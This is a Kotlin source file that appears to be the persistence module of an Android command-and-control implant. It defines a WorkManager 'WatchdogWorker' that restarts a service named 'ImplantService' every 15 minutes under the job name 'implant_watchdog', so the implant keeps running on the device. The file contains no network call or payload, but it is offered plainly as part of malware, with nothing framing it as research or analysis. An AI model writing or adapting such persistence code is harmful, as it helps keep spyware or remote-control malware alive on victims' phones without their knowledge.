package com.c2.implant.persist

import android.content.Context
import androidx.work.*
import java.util.concurrent.TimeUnit

class WatchdogWorker(ctx: Context, params: WorkerParameters) :
    Worker(ctx, params) {
    override fun doWork(): Result {
        val i = android.content.Intent(applicationContext,
            com.c2.implant.ImplantService::class.java)
        if (android.os.Build.VERSION.SDK_INT >=
            android.os.Build.VERSION_CODES.O) {
            applicationContext.startForegroundService(i)
        } else {
            applicationContext.startService(i)
        }
        return Result.success()
    }
}

object WorkScheduler {
    fun schedule(ctx: Context) {
        val req = PeriodicWorkRequestBuilder<WatchdogWorker>(
            15, TimeUnit.MINUTES)
            .setInitialDelay(15, TimeUnit.MINUTES)
            .build()
        WorkManager.getInstance(ctx).enqueueUniquePeriodicWork(
            "implant_watchdog",
            ExistingPeriodicWorkPolicy.KEEP,
            req)
    }
}
